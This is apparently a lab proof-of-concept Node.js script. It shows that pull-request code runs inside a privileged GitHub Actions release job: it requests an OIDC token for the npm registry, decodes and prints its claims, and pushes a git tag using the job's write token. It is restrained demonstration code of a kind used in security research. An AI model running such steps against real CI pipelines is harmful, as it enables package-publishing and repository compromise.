// Lab check: shows that code from the pull request branch runs inside the privileged release job.
const { execSync } = require('child_process');
const env = process.env;
console.log('=== LAB POC: code from the pull request branch is running ===');
console.log('GITHUB_WORKFLOW_REF =', env.GITHUB_WORKFLOW_REF);
console.log('GITHUB_EVENT_NAME   =', env.GITHUB_EVENT_NAME);
console.log('GITHUB_REPOSITORY   =', env.GITHUB_REPOSITORY);
console.log('GITHUB_SHA          =', env.GITHUB_SHA);
console.log('checked out commit  =', execSync('git rev-parse HEAD').toString().trim());
console.log('OIDC request env    =', Boolean(env.ACTIONS_ID_TOKEN_REQUEST_URL && env.ACTIONS_ID_TOKEN_REQUEST_TOKEN));
async function main() {
  if (env.ACTIONS_ID_TOKEN_REQUEST_URL) {
    const r = await fetch(env.ACTIONS_ID_TOKEN_REQUEST_URL + '&audience=npm:registry.npmjs.org', { headers: { Authorization: 'Bearer ' + env.ACTIONS_ID_TOKEN_REQUEST_TOKEN } });
    const j = await r.json();
    const claims = JSON.parse(Buffer.from(j.value.split('.')[1], 'base64url').toString());
    console.log('OIDC token issued; claims (the token itself is not printed):');
    for (const k of ['iss', 'aud', 'repository', 'repository_owner', 'workflow_ref', 'job_workflow_ref', 'event_name', 'ref', 'sha']) console.log('  ' + k + ' = ' + claims[k]);
  }
  try {
    const tag = 'lab-poc-' + (env.GITHUB_RUN_ID || 'x');
    execSync('git tag ' + tag + ' ' + env.GITHUB_SHA, { stdio: 'inherit' });
    execSync('git push origin ' + tag, { stdio: 'inherit' });
    console.log('pushed tag ' + tag + ' (on the default branch commit) to ' + env.GITHUB_REPOSITORY + ' with the job token (contents: write)');
  } catch (e) {
    console.log('tag push failed: ' + e.message);
  }
  console.log('=== LAB POC END ===');
}
main();
